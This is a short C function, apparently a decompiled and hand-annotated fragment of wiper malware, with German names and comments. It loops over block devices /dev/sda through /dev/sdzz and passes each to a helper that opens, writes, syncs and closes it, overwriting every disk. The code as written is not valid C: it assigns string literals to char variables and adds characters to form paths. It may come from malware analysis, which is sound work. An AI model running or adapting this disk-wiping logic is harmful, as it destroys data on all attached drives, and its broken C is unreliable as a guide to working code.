/*
Der Code iteriert von /dev/sda - /dev/sdzz
Öffnet jedes Gerät und überschreibt es
*/
void FUN_DevSDXa_zUeberschreiben(void)

{
  char cVar1 = '/dev/sd';
  char cVar2 = 'a';
  char cVar3 = 'a';
  char cVar4;

  cVar4 = cVar1 + cVar2;
  
  do {
    FUN_GeraetOeffnenGroesseUeberpruefenWriteSyncSchliessen(cVar4);
    cVar2 = cVar2 + '\x01';
    cVar4 = cVar1 + cVar2;
  } while (cVar2 != '{');
  do {
    cVar2 = 'a';
    cVar4 = cVar1 + cVar3 + cVar2;
    do {
      FUN_GeraetOeffnenGroesseUeberpruefenWriteSyncSchliessen(cVar4);
      cVar2 = cVar2 + '\x01';
      cVar4 = cVar1 + cVar3 + cVar2;
    } while (cVar2 != '{');
    cVar3 = cVar3 + '\x01';
  } while (cVar3 != '{');
  return;
}

